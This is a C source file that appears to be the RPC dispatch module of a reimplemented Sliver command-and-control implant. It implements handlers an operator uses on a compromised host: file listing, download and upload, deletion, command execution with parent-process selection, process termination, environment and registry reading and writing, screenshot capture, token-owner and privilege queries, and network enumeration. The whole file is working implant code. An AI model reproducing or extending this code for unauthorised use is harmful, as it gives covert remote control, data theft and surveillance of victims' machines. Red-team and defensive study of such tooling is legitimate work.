/* src/rpc/dispatch.c - handler table and the first slice of Sliver RPCs. */
#include "sliver/rpc.h"
#include "sliver/runtime.h"

#include <errno.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/fs.h"
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/privs.h"
#include "sliver/screenshot.h"
#include "sliver/dllload.h"
#include "sliver/services.h"
#include "sliver/token.h"
#include "sliver/runas.h"
#include "sliver/inject.h"
#include "sliver/ext.h"
#include "sliver/extfiles.h"

/* Largest argument blob a caller may hand an extension. */
#define EXT_ARGS_MAX (64u * 1024u)
#include "sliver/crypto.h"
#if defined(_WIN32)
#include <direct.h>
#else
#include <sys/stat.h>
#include <sys/types.h>
#endif
#include "sliver/proc.h"

/* Forward declaration: the handler table lives above the implementations. */
static int handle_ping_impl(const sliver_envelope_t *req, sliver_buf_t *out);

#define SLIVER_LS_MAX_ENTRIES 4096

typedef int (*rpc_handler_fn)(const sliver_envelope_t *req, sliver_buf_t *out);

typedef struct {
  uint32_t req_type;
  uint32_t resp_type;
  rpc_handler_fn fn;
} rpc_entry_t;

/* --- Ls ---------------------------------------------------------------- */
typedef struct {
  sliver_file_info_t *files;
  size_t count;
  size_t cap;
  int overflow;
} ls_ctx_t;

static int ls_collect(const sliver_dir_entry_t *entry, void *ctx) {
  ls_ctx_t *c = (ls_ctx_t *)ctx;
  sliver_file_info_t *slot;

  if (c->count >= c->cap) {
    c->overflow = 1;
    return 1; /* stop iterating */
  }
  slot = &c->files[c->count++];
  memset(slot, 0, sizeof(*slot));
  (void)snprintf(slot->name, sizeof(slot->name), "%s", entry->name);
  slot->is_dir = entry->is_dir;
  slot->size = entry->size;
  slot->mtime = entry->mtime;
  (void)snprintf(slot->mode, sizeof(slot->mode), "%s", entry->mode);
  (void)snprintf(slot->link, sizeof(slot->link), "%s", entry->link);
  return 0;
}

int sliver_rpc_handle_ls(const sliver_envelope_t *req, sliver_buf_t *out) {
  char path[1024];
  char cwd[1024];
  char absolute[1024];
  ls_ctx_t ctx;
  int exists;
  int rc;

  if (sliver_ls_req_decode(req->data, req->data_len, path, sizeof(path)) != 0) {
    sliver_rpc_set_error("ls: malformed request");
    return -1;
  }
  if (path[0] == '\0') {
    if (sliver_fs_getcwd(cwd, sizeof(cwd)) != 0) {
      return -1;
    }
    (void)strncpy(path, cwd, sizeof(path) - 1);
    path[sizeof(path) - 1] = '\0';
  }
  exists = sliver_fs_exists(path);

  /* Cap the listing by what the transport can actually carry: on a 48 KiB budget a
   * 4096-entry listing would be built (2.4 MB) only to be refused at send time. */
  {
    size_t entries = SLIVER_LS_MAX_ENTRIES;
    size_t limit = sliver_rpc_reply_limit();
    if (limit != 0) {
      size_t per_entry = sizeof(sliver_file_info_t) + 3 * 128; /* name/path/link + tags */
      size_t capped = limit / per_entry;
      if (capped == 0) {
        capped = 1;
      }
      if (capped < entries) {
        entries = capped;
      }
    }
    ctx.files = (sliver_file_info_t *)calloc(entries, sizeof(sliver_file_info_t));
    ctx.count = 0;
    ctx.cap = entries;
  }
  ctx.overflow = 0;
  if (ctx.files == NULL) {
    return -1;
  }
  if (exists) {
    (void)sliver_fs_list(path, ls_collect, &ctx);
  }
  if (ctx.overflow) {
    LOG_WARN("rpc: ls truncated at %d entries", SLIVER_LS_MAX_ENTRIES);
  }

  /* Report the absolute path back, like the Go implant does. */
  if (sliver_fs_abspath(path, absolute, sizeof(absolute)) != 0) {
    (void)strncpy(absolute, path, sizeof(absolute) - 1);
    absolute[sizeof(absolute) - 1] = '\0';
  }
  rc = sliver_ls_encode(out, absolute, exists, ctx.files, ctx.count);
  free(ctx.files);
  return rc;
}

/* --- Pwd --------------------------------------------------------------- */
int sliver_rpc_handle_pwd(const sliver_envelope_t *req, sliver_buf_t *out) {
  char cwd[1024];
  (void)req;
  if (sliver_fs_getcwd(cwd, sizeof(cwd)) != 0) {
    return -1;
  }
  return sliver_pwd_encode(out, cwd, NULL);
}

/* --- Cd ---------------------------------------------------------------- */
int sliver_rpc_handle_cd(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_path_req_t p;
  char cwd[1024];
  char err[256];

  if (sliver_path_req_decode(req->data, req->data_len, &p) != 0) {
    return -1;
  }
  err[0] = '\0';
  if (sliver_fs_chdir(p.path) != 0) {
    (void)snprintf(err, sizeof(err), "chdir %.*s: failed", (int)(sizeof(err) / 2), p.path);
  }
  if (sliver_fs_getcwd(cwd, sizeof(cwd)) != 0) {
    (void)snprintf(cwd, sizeof(cwd), "%s", p.path);
  }
  LOG_DEBUG("rpc: cd '%s' -> %s", p.path, cwd);
  return sliver_pwd_encode(out, cwd, err);
}

/* --- Rm ---------------------------------------------------------------- */
int sliver_rpc_handle_rm(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_path_req_t p;
  char err[256];

  if (sliver_path_req_decode(req->data, req->data_len, &p) != 0) {
    return -1;
  }
  err[0] = '\0';
  if (sliver_fs_remove(p.path, p.recursive, p.force) != 0) {
    (void)snprintf(err, sizeof(err), "rm %.*s: failed", (int)(sizeof(err) / 2), p.path);
  }
  return sliver_path_resp_encode(out, p.path, err);
}

/* --- Mkdir ------------------------------------------------------------- */
int sliver_rpc_handle_mkdir(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_path_req_t p;
  char err[256];

  if (sliver_path_req_decode(req->data, req->data_len, &p) != 0) {
    return -1;
  }
  err[0] = '\0';
  if (sliver_fs_mkdir(p.path) != 0) {
    (void)snprintf(err, sizeof(err), "mkdir %.*s: failed", (int)(sizeof(err) / 2), p.path);
  }
  return sliver_path_resp_encode(out, p.path, err);
}

/* --- Ps ---------------------------------------------------------------- */
int sliver_rpc_handle_ps(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_proc_t *procs = NULL;
  sliver_proc_info_t *infos = NULL;
  size_t count = 0;
  size_t i;
  int rc;

  (void)req;
  if (sliver_proc_list(&procs, &count) != 0) {
    return sliver_ps_encode(out, NULL, 0, "ps: cannot enumerate processes");
  }
  infos = (sliver_proc_info_t *)calloc(count == 0 ? 1 : count, sizeof(sliver_proc_info_t));
  if (infos == NULL) {
    sliver_proc_free(procs);
    return -1;
  }
  for (i = 0; i < count; ++i) {
    infos[i].pid = procs[i].pid;
    infos[i].ppid = procs[i].ppid;
    infos[i].exe = procs[i].exe;
    infos[i].owner = procs[i].owner;
    infos[i].session_id = procs[i].session_id;
    infos[i].cmdline = procs[i].cmdline;
    infos[i].arch = procs[i].arch;
  }
  rc = sliver_ps_encode(out, infos, count, NULL);
  free(infos);
  sliver_proc_free(procs);
  return rc;
}

/* --- Terminate --------------------------------------------------------- */
int sliver_rpc_handle_terminate(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t pid = 0;
  int force = 0;
  char err[128];

  if (sliver_terminate_req_decode(req->data, req->data_len, &pid, &force) != 0) {
    return -1;
  }
  err[0] = '\0';
  if (sliver_proc_terminate(pid, force) != 0) {
    (void)snprintf(err, sizeof(err), "terminate %d: failed", (int)pid);
  }
  return sliver_terminate_encode(out, pid, err);
}

/* --- Env --------------------------------------------------------------- */
int sliver_rpc_handle_env(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_env_t *vars = NULL;
  sliver_env_pair_t *pairs = NULL;
  size_t count = 0;
  size_t i;
  int rc;

  (void)req;
  if (sliver_env_list(&vars, &count) != 0) {
    return sliver_env_encode(out, NULL, 0, "env: cannot read environment");
  }
  pairs = (sliver_env_pair_t *)calloc(count == 0 ? 1 : count, sizeof(sliver_env_pair_t));
  if (pairs == NULL) {
    sliver_env_free(vars);
    return -1;
  }
  for (i = 0; i < count; ++i) {
    pairs[i].key = vars[i].key;
    pairs[i].value = vars[i].value;
  }
  rc = sliver_env_encode(out, pairs, count, NULL);
  free(pairs);
  sliver_env_free(vars);
  return rc;
}

/* --- Download ---------------------------------------------------------- */
int sliver_rpc_handle_download(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_download_req_t dl;
  sliver_buf_t chunk;
  int64_t limit = SLIVER_DOWNLOAD_MAX_BYTES;
  int64_t stop = 0;
  int exists;
  int is_dir = 0;
  int read_files = 0;
  char errbuf[160];
  const char *err = NULL;
  int rc;

  sliver_buf_init(&chunk);
  if (sliver_download_req_decode(req->data, req->data_len, &dl) != 0) {
    sliver_rpc_set_error("download: malformed request");
    return -1;
  }
  if (dl.start < 0) {
    return sliver_download_encode(out, dl.path, 0, 0, 0, NULL, 0, 0, 0,
                                  "download: negative offset");
  }
  exists = sliver_fs_exists(dl.path);
  is_dir = sliver_fs_is_dir(dl.path);
  if (exists && !is_dir) {
    /* The session mode of the Go implant returns the whole file in one
     * Download message (there is no chunked continuation on either side), so a
     * 64 KiB read here silently truncated every larger file. */
    if (dl.stop > dl.start && dl.stop - dl.start < limit) {
      limit = dl.stop - dl.start;
    }
    /* Honour MaxBytes (e.g. `head -c` style requests). */
    if (dl.max_bytes > 0 && dl.max_bytes < limit) {
      limit = dl.max_bytes;
    }
    if (sliver_fs_read_chunk(dl.path, dl.start, limit, &chunk) == 0) {
      read_files = 1;
      /* Report a cut file instead of handing the operator a truncated one. */
      if ((int64_t)chunk.len >= limit) {
        int64_t size = sliver_fs_size(dl.path);
        if (size > (int64_t)chunk.len) {
          (void)snprintf(errbuf, sizeof(errbuf),
                         "download: file is %lld bytes, only the first %lld were sent "
                         "(implant limit per message)",
                         (long long)size, (long long)chunk.len);
          err = errbuf;
        }
      }
    } else {
      err = "download: cannot read file";
    }
    stop = dl.start + (int64_t)chunk.len;
  } else {
    stop = dl.start;
  }
  if (err == NULL && !exists) {
    err = "download: no such file";
  }
  rc = sliver_download_encode(out, dl.path, exists, dl.start, stop, chunk.data, chunk.len, is_dir,
                              read_files, err);
  sliver_buf_free(&chunk);
  return rc;
}

/* --- Upload ------------------------------------------------------------ */
int sliver_rpc_handle_upload(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_upload_req_t up;
  char err[256];
  int ok;

  if (sliver_upload_req_decode(req->data, req->data_len, &up) != 0) {
    sliver_rpc_set_error("upload: malformed request");
    return -1;
  }
  err[0] = '\0';
  ok = sliver_fs_write_chunk(up.path, up.data, up.data_len, up.overwrite) == 0;
  if (!ok) {
    (void)snprintf(err, sizeof(err), "upload %.*s: write failed (errno %d, len %u)", (int)(sizeof(err) / 2), up.path,
                   errno, (unsigned)up.data_len);
  }
  return sliver_upload_encode(out, up.path, ok ? 1 : 0, ok ? 0 : 1, err);
}

/* --- Execute ----------------------------------------------------------- */
typedef struct {
  char path[1024];
  char args[SLIVER_EXEC_MAX_ARGS][512];
  size_t argc;
  int output;
  int background;
  char stdout_path[1024];
  char stderr_path[1024];
  uint32_t ppid;
  sliver_exec_env_t env[SLIVER_EXEC_MAX_ENV];
  size_t env_count;
  int64_t envelope_id;
} exec_job_t;

static sliver_rpc_send_fn g_rpc_send = NULL;

void sliver_rpc_set_sender(sliver_rpc_send_fn fn) { g_rpc_send = fn; }

/* Default is "full" so a scheduler that never calls the setter behaves exactly
 * as before (session). The beacon clears SLIVER_CAP_TUNNEL. */
static unsigned g_rpc_caps = SLIVER_CAP_TUNNEL;

void sliver_rpc_set_capabilities(unsigned caps) { g_rpc_caps = caps; }

int sliver_rpc_has_capability(unsigned cap) { return (g_rpc_caps & cap) != 0; }

static void execute_worker(void *arg) {
  exec_job_t *job = (exec_job_t *)arg;
  const char *argv[SLIVER_EXEC_MAX_ARGS];
  sliver_buf_t out_buf;
  sliver_buf_t err_buf;
  sliver_buf_t msg;
  uint32_t pid = 0;
  uint32_t status = 0;
  size_t i;

  for (i = 0; i < job->argc; ++i) {
    argv[i] = job->args[i];
  }
  sliver_buf_init(&out_buf);
  sliver_buf_init(&err_buf);
  {
    const char *start_err = NULL;
    if (job->background) {
      /* Background: report the pid and return immediately, the child lives on. */
      sliver_child_t *child = NULL;
      if (sliver_child_spawn(job->path, argv, job->argc, &child, &pid) == 0) {
        /* The child runs detached; close stdin so it does not block. */
        sliver_child_close_stdin(child);
        sliver_child_free(child);
      } else {
        status = 1;
        start_err = "execute: cannot start process";
      }
    } else if (sliver_proc_exec(job->path, argv, job->argc, job->output, &out_buf, &err_buf,
                                &pid, &status, job->ppid, job->env, job->env_count) != 0) {
      /* Only a failure to *start* the child is an error: a non-zero exit code is
       * reported through Status like the Go implant does. The Win32 code is the
       * only way to tell "bad path" from "ppid refused" apart. */
      LOG_WARN("exec: start failed (win32 %lu, ppid %u)", sliver_child_last_error(),
               (unsigned)job->ppid);
      status = 1;
      start_err = "execute: cannot start process";
    }
    LOG_DEBUG("exec: child done status=%u out=%u err=%u, sending response", status,
              (unsigned)out_buf.len, (unsigned)err_buf.len);
    /* `output` (redirect) writes captured output to the requested files and
     * leaves the response's stdout/stderr empty, matching the Go implant. */
    if (job->output) {
      if (job->stdout_path[0] != '\0' && out_buf.len != 0) {
        (void)sliver_fs_write_chunk(job->stdout_path, out_buf.data, out_buf.len, 1);
        sliver_buf_free(&out_buf);
        sliver_buf_init(&out_buf);
      }
      if (job->stderr_path[0] != '\0' && err_buf.len != 0) {
        (void)sliver_fs_write_chunk(job->stderr_path, err_buf.data, err_buf.len, 1);
        sliver_buf_free(&err_buf);
        sliver_buf_init(&err_buf);
      }
    }
    sliver_buf_init(&msg);
    /* A transport with a per-message budget (DNS) cannot ship a megabyte of
     * directory listing; answer with an explicit error instead of a timeout. Both
     * branches must reach the send below: an earlier version encoded the error but
     * only sent inside the success branch, so the operator saw nothing at all. */
    if (sliver_rpc_reply_limit() != 0 && (out_buf.len + err_buf.len) > sliver_rpc_reply_limit()) {
      char limit_err[192];
      (void)snprintf(limit_err, sizeof(limit_err),
                     "output too large for this transport (%u bytes, limit %u); redirect it "
                     "to a file and download, or filter it on the target",
                     (unsigned)(out_buf.len + err_buf.len), (unsigned)sliver_rpc_reply_limit());
      LOG_WARN("exec: %s", limit_err);
      sliver_buf_free(&out_buf);
      sliver_buf_init(&out_buf);
      (void)sliver_execute_encode(&msg, status, NULL, 0, NULL, 0, pid, limit_err);
    } else {
      (void)sliver_execute_encode(&msg, status, out_buf.data, out_buf.len, err_buf.data,
                                  err_buf.len, pid, start_err);
    }
    if (msg.len != 0 && g_rpc_send != NULL) {
      int src = g_rpc_send(job->envelope_id, SLIVER_MSG_EXECUTE_REQ, msg.data, msg.len);
      (void)src; /* only the debug log uses it, and that may compile out */
      LOG_DEBUG("exec: response id=%lld -> %d (%u bytes)", (long long)job->envelope_id, src,
                (unsigned)msg.len);
    }
  }
  sliver_buf_free(&msg);
  sliver_buf_free(&out_buf);
  sliver_buf_free(&err_buf);
  free(job);
}

int sliver_rpc_execute_async(const sliver_envelope_t *req) {
  sliver_execute_req_t ex;
  exec_job_t *job;
  sliver_thread_t *thread;

  if (sliver_execute_req_decode(req->data, req->data_len, &ex) != 0) {
    return -1;
  }
  job = (exec_job_t *)calloc(1, sizeof(*job));
  if (job == NULL) {
    return -1;
  }
  (void)snprintf(job->path, sizeof(job->path), "%s", ex.path);
  job->argc = ex.argc;
  for (size_t i = 0; i < ex.argc; ++i) {
    (void)snprintf(job->args[i], sizeof(job->args[i]), "%s", ex.args[i]);
  }
  job->output = ex.output;
  job->background = ex.background;
  job->ppid = ex.ppid > 0 ? (uint32_t)ex.ppid : 0u;
  job->env_count = ex.env_count;
  for (size_t i = 0; i < ex.env_count; ++i) {
    (void)snprintf(job->env[i].key, sizeof(job->env[i].key), "%s", ex.env[i].key);
    (void)snprintf(job->env[i].value, sizeof(job->env[i].value), "%s", ex.env[i].value);
  }
  (void)snprintf(job->stdout_path, sizeof(job->stdout_path), "%s", ex.stdout_path);
  (void)snprintf(job->stderr_path, sizeof(job->stderr_path), "%s", ex.stderr_path);
  job->envelope_id = req->id;
  thread = sliver_thread_create(execute_worker, job);
  if (thread == NULL) {
    free(job);
    return -1;
  }
  sliver_thread_detach(thread); /* fire and forget: the worker frees its job */
  return 0;
}

static int sliver_rpc_handle_execute_async_entry(const sliver_envelope_t *req,
                                                sliver_buf_t *out) {
  (void)out;
  if (sliver_rpc_execute_async(req) != 0) {
    return -1;
  }
  return -2; /* the worker thread answers with the request envelope id */
}

/* --- Whoami (Windows CurrentTokenOwner) -------------------------------- */
int sliver_rpc_handle_token_owner(const sliver_envelope_t *req, sliver_buf_t *out) {
  char user[256];
  (void)req;
  user[0] = 0;
  /* DOMAIN\user of the token in effect on this thread; the Go implant reports
   * the same shape and it tracks make-token/rev2self. */
  if (sliver_token_owner(user, sizeof(user)) != 0 || user[0] == '\0') {
    if (sliver_username(user, sizeof(user)) != 0) {
      (void)snprintf(user, sizeof(user), "%s", "unknown");
    }
  }
  return sliver_current_token_owner_encode(out, user);
}

/* --- Cp / Mv / Chmod / Chtimes ----------------------------------------- */
/* A Windows path whose separators were eaten before reaching us arrives as
 * "C:Windowswin.ini". Report that clearly instead of a bare copy failure. */
static int path_looks_mangled(const char *p) {
  if (p == NULL || p[0] == 0) {
    return 0;
  }
#if defined(_WIN32)
  if (p[1] == ':' && p[2] != 0 && p[2] != '\\' && p[2] != '/') {
    return 1;
  }
#endif
  return 0;
}

static int handle_cp_entry(const sliver_envelope_t *req, sliver_buf_t *out) {
  char src[1024];
  char dst[1024];
  int64_t written = 0;
  char err[256];

  if (sliver_src_dst_decode(req->data, req->data_len, src, sizeof(src), dst, sizeof(dst)) != 0) {
    return -1;
  }
  err[0] = 0;
  if (src[0] == 0 || dst[0] == 0) {
    (void)snprintf(err, sizeof(err), "%s", "cp: missing src or dst");
  } else if (path_looks_mangled(src) || path_looks_mangled(dst)) {
    (void)snprintf(err, sizeof(err), "%s",
                   "cp: path separators were lost before the implant saw them; "
                   "escape backslashes (C:\\\\Windows\\\\win.ini)");
  } else if (sliver_fs_copy(src, dst, &written) != 0) {
    char fserr[256];
    (void)sliver_fs_error_message(fserr, sizeof(fserr));
    (void)snprintf(err, sizeof(err), "cp %.*s -> %.*s: %.*s", (int)(sizeof(err) / 4), src,
                            (int)(sizeof(err) / 4), dst, (int)(sizeof(err) / 4), fserr);
  }
  LOG_DEBUG("rpc: cp %s -> %s (%lld bytes)", src, dst, (long long)written);
  return sliver_cp_encode(out, src, dst, written, err);
}

static int handle_mv_entry(const sliver_envelope_t *req, sliver_buf_t *out) {
  char src[1024];
  char dst[1024];
  char err[256];

  if (sliver_src_dst_decode(req->data, req->data_len, src, sizeof(src), dst, sizeof(dst)) != 0) {
    return -1;
  }
  err[0] = 0;
  if (src[0] == 0 || dst[0] == 0) {
    (void)snprintf(err, sizeof(err), "%s", "mv: missing src or dst");
  } else if (path_looks_mangled(src) || path_looks_mangled(dst)) {
    (void)snprintf(err, sizeof(err), "%s",
                   "mv: path separators were lost before the implant saw them; "
                   "escape backslashes (C:\\\\Windows\\\\win.ini)");
  } else if (sliver_fs_move(src, dst) != 0) {
    char fserr[256];
    (void)sliver_fs_error_message(fserr, sizeof(fserr));
    (void)snprintf(err, sizeof(err), "mv %.*s -> %.*s: %.*s", (int)(sizeof(err) / 4), src,
                            (int)(sizeof(err) / 4), dst, (int)(sizeof(err) / 4), fserr);
  }
  LOG_DEBUG("rpc: mv %s -> %s", src, dst);
  return sliver_mv_encode(out, src, dst, err);
}

static int handle_chmod_entry(const sliver_envelope_t *req, sliver_buf_t *out) {
  char path[1024];
  char mode[32];
  int recursive = 0;
  char err[256];

  if (sliver_chmod_req_decode(req->data, req->data_len, path, sizeof(path), mode, sizeof(mode),
                              &recursive) != 0) {
    return -1;
  }
  err[0] = 0;
  if (sliver_fs_chmod(path, mode, recursive) != 0) {
    char fserr[256];
    (void)sliver_fs_error_message(fserr, sizeof(fserr));
    (void)snprintf(err, sizeof(err), "chmod %.*s %.*s: %.*s", (int)(sizeof(err) / 4), path,
                             (int)(sizeof(err) / 4), mode, (int)(sizeof(err) / 4), fserr);
  }
  return sliver_path_resp_encode(out, path, err);
}

static int handle_chtimes_entry(const sliver_envelope_t *req, sliver_buf_t *out) {
  char path[1024];
  int64_t atime = 0;
  int64_t mtime = 0;
  char err[256];

  if (sliver_chtimes_req_decode(req->data, req->data_len, path, sizeof(path), &atime, &mtime) != 0) {
    return -1;
  }
  err[0] = 0;
  if (sliver_fs_settimes(path, atime, mtime) != 0) {
    char fserr[256];
    (void)sliver_fs_error_message(fserr, sizeof(fserr));
    (void)snprintf(err, sizeof(err), "chtimes %.*s: %.*s", (int)(sizeof(err) / 3), path, (int)(sizeof(err) / 3), fserr);
  }
  return sliver_path_resp_encode(out, path, err);
}

/* --- ifconfig ---------------------------------------------------------- */
static int handle_ifconfig(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_iface_t ifs[32];
  int n;

  (void)req;
  n = sliver_net_list(ifs, (int)(sizeof(ifs) / sizeof(ifs[0])));
  LOG_DEBUG("rpc: ifconfig -> %d interface(s)", n);
  return sliver_ifconfig_encode(out, ifs, n > 0 ? n : 0,
                                n < 0 ? "ifconfig: enumeration failed" : NULL);
}

/* --- async wrapper for file operations ---------------------------------- */
typedef struct {
  int kind;
  int64_t envelope_id;
  uint8_t *data;
  size_t len;
} file_job_t;

enum { FILE_JOB_CP = 1, FILE_JOB_MV, FILE_JOB_CHMOD, FILE_JOB_CHTIMES };

static int handle_cp_entry(const sliver_envelope_t *req, sliver_buf_t *out);
static int handle_mv_entry(const sliver_envelope_t *req, sliver_buf_t *out);
static int handle_chmod_entry(const sliver_envelope_t *req, sliver_buf_t *out);
static int handle_chtimes_entry(const sliver_envelope_t *req, sliver_buf_t *out);

static void file_worker(void *arg) {
  file_job_t *job = (file_job_t *)arg;
  sliver_envelope_t env;
  sliver_buf_t resp;
  uint32_t type = 0;
  int rc = -1;

  memset(&env, 0, sizeof(env));
  env.id = job->envelope_id;
  env.data = job->data;
  env.data_len = job->len;
  sliver_buf_init(&resp);

  switch (job->kind) {
    case FILE_JOB_CP:
      type = SLIVER_MSG_CP;
      rc = handle_cp_entry(&env, &resp);
      break;
    case FILE_JOB_MV:
      type = SLIVER_MSG_MV;
      rc = handle_mv_entry(&env, &resp);
      break;
    case FILE_JOB_CHMOD:
      type = SLIVER_MSG_CHMOD;
      rc = handle_chmod_entry(&env, &resp);
      break;
    case FILE_JOB_CHTIMES:
      type = SLIVER_MSG_CHTIMES;
      rc = handle_chtimes_entry(&env, &resp);
      break;
    default:
      break;
  }
  if (rc == 0) {
    if (g_rpc_send != NULL) {
      (void)g_rpc_send(job->envelope_id, type, resp.data, resp.len);
    }
  } else if (type != 0 && g_rpc_send != NULL) {
    /* A failed cp/mv/chmod/chtimes used to produce no reply at all, so the operator
     * saw an RPC timeout instead of the reason. Encode with the message own encoder:
     * a bare Response body is not a valid Cp for the server unmarshal. */
    sliver_buf_t err_buf;
    const char *reason = "file operation failed (see the implant log)";
    int erc = -1;

    sliver_buf_init(&err_buf);
    switch (job->kind) {
      case FILE_JOB_CP:
        erc = sliver_cp_encode(&err_buf, "", "", 0, reason);
        break;
      case FILE_JOB_MV:
        erc = sliver_mv_encode(&err_buf, "", "", reason);
        break;
      default:
        erc = sliver_empty_response_encode(&err_buf, reason);
        break;
    }
    if (erc == 0) {
      (void)g_rpc_send(job->envelope_id, type, err_buf.data, err_buf.len);
      LOG_WARN("rpc: file job %d failed - error reply sent", job->kind);
    }
    sliver_buf_free(&err_buf);
  }
  sliver_buf_free(&resp);
  free(job->data);
  free(job);
}

/* Copies the request and hands the work to a worker thread so a slow copy never
 * stalls the session read loop (the peer keepalive would kill the session). */
static int start_file_job(const sliver_envelope_t *req, int kind) {
  file_job_t *job = (file_job_t *)calloc(1, sizeof(*job));
  sliver_thread_t *th;

  if (job == NULL) {
    return -1;
  }
  job->kind = kind;
  job->envelope_id = req->id;
  job->len = req->data_len;
  if (req->data_len != 0) {
    job->data = (uint8_t *)malloc(req->data_len);
    if (job->data == NULL) {
      free(job);
      return -1;
    }
    memcpy(job->data, req->data, req->data_len);
  }
  th = sliver_thread_create(file_worker, job);
  if (th == NULL) {
    free(job->data);
    free(job);
    return -1;
  }
  sliver_thread_detach(th);
  return 0;
}

static int handle_cp_async(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)out;
  return start_file_job(req, FILE_JOB_CP) == 0 ? -2 : -1;
}

static int handle_mv_async(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)out;
  return start_file_job(req, FILE_JOB_MV) == 0 ? -2 : -1;
}

static int handle_chmod_async(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)out;
  return start_file_job(req, FILE_JOB_CHMOD) == 0 ? -2 : -1;
}

static int handle_chtimes_async(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)out;
  return start_file_job(req, FILE_JOB_CHTIMES) == 0 ? -2 : -1;
}

/* --- table ------------------------------------------------------------- */
/* --- netstat / mount ---------------------------------------------------- */
static int handle_netstat(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_sock_t socks[512];
  int n;

  (void)req;
  n = sliver_net_sockets(socks, (int)(sizeof(socks) / sizeof(socks[0])));
  LOG_DEBUG("rpc: netstat -> %d entries", n);
  return sliver_netstat_encode(out, socks, n > 0 ? n : 0,
                               n < 0 ? "netstat: enumeration failed" : NULL);
}

static int handle_mount(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_mount_t mounts[26];
  int n;

  (void)req;
  n = sliver_fs_mounts(mounts, (int)(sizeof(mounts) / sizeof(mounts[0])));
  LOG_DEBUG("rpc: mount -> %d volume(s)", n);
  return sliver_mount_encode(out, mounts, n > 0 ? n : 0,
                             n < 0 ? "mount: enumeration failed" : NULL);
}


/* --- registry handlers (Windows) ---------------------------------------- */
#if defined(_WIN32)
#include "sliver/registry.h"

static int handle_reg_read(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reg_req_t rr;
  char value[1024];
  uint8_t binary[4096];
  size_t binary_len = 0;
  uint32_t type = 0;
  char err[256];
  int rc;

  if (sliver_reg_req_decode(req->data, req->data_len, &rr) != 0) {
    return -1;
  }
  value[0] = 0;
  err[0] = 0;
  rc = sliver_reg_read(rr.hive, rr.path, rr.key, value, sizeof(value), binary, sizeof(binary),
                       &binary_len, &type);
  if (rc != 0) {
    (void)snprintf(err, sizeof(err), "%s", "registry: could not read value");
  }
  LOG_DEBUG("rpc: registry read %s\\%s -> %s", rr.path, rr.key, rc == 0 ? "ok" : "failed");
  return sliver_reg_read_encode(out, value, binary, binary_len, type, err);
}

static int handle_reg_write(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reg_req_t rr;
  char err[256];

  if (sliver_reg_req_decode(req->data, req->data_len, &rr) != 0) {
    return -1;
  }
  err[0] = 0;
  if (sliver_reg_write(rr.hive, rr.path, rr.key, rr.type, rr.string_value, rr.byte_value,
                       rr.byte_len, rr.dword, rr.qword) != 0) {
    (void)snprintf(err, sizeof(err), "%s", "registry: could not write value");
  }
  return sliver_empty_response_encode(out, err);
}

static int handle_reg_create(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reg_req_t rr;
  char err[256];

  if (sliver_reg_req_decode(req->data, req->data_len, &rr) != 0) {
    return -1;
  }
  err[0] = 0;
  if (sliver_reg_create(rr.hive, rr.path, rr.key) != 0) {
    (void)snprintf(err, sizeof(err), "%s", "registry: could not create key");
  }
  return sliver_empty_response_encode(out, err);
}

static int handle_reg_delete(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reg_req_t rr;
  char err[256];

  if (sliver_reg_req_decode(req->data, req->data_len, &rr) != 0) {
    return -1;
  }
  err[0] = 0;
  if (sliver_reg_delete(rr.hive, rr.path, rr.key) != 0) {
    (void)snprintf(err, sizeof(err), "%s", "registry: could not delete key or value");
  }
  return sliver_empty_response_encode(out, err);
}

static int handle_reg_subkeys(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reg_req_t rr;
  char names[256][256];
  int n;
  char err[256];

  if (sliver_reg_req_decode(req->data, req->data_len, &rr) != 0) {
    return -1;
  }
  err[0] = 0;
  n = sliver_reg_subkeys(rr.hive, rr.path, names, 256);
  if (n < 0) {
    (void)snprintf(err, sizeof(err), "%s", "registry: could not list subkeys");
    n = 0;
  }
  return sliver_reg_names_encode(out, names, n, err);
}

static int handle_reg_values(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reg_req_t rr;
  char names[256][256];
  int n;
  char err[256];

  if (sliver_reg_req_decode(req->data, req->data_len, &rr) != 0) {
    return -1;
  }
  err[0] = 0;
  n = sliver_reg_values(rr.hive, rr.path, names, 256);
  if (n < 0) {
    (void)snprintf(err, sizeof(err), "%s", "registry: could not list values");
    n = 0;
  }
  return sliver_reg_names_encode(out, names, n, err);
}
#endif /* _WIN32 */


/* --- screenshot / getprivs ---------------------------------------------- */
static int handle_screenshot(const sliver_envelope_t *req, sliver_buf_t *out) {
  uint8_t *data = NULL;
  size_t len = 0;
  int rc;

  (void)req;
  if (sliver_screenshot_capture(&data, &len) != 0) {
    return sliver_screenshot_encode(out, NULL, 0, "screenshot: capture failed");
  }
  rc = sliver_screenshot_encode(out, data, len, NULL);
  free(data);
  LOG_DEBUG("rpc: screenshot %u bytes", (unsigned)len);
  return rc;
}

#if defined(_WIN32)
static int handle_getprivs(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_priv_t privs[64];
  char integrity[32];
  char proc_name[256];
  int n;

  (void)req;
  integrity[0] = 0;
  proc_name[0] = 0;
  n = sliver_getprivs(privs, 64, integrity, sizeof(integrity), proc_name, sizeof(proc_name));
  LOG_DEBUG("rpc: getprivs -> %d privileges (%s)", n, integrity);
  if (n < 0) {
    return sliver_getprivs_encode(out, NULL, 0, NULL, NULL, "getprivs: token query failed");
  }
  return sliver_getprivs_encode(out, privs, n, integrity, proc_name, NULL);
}
#endif


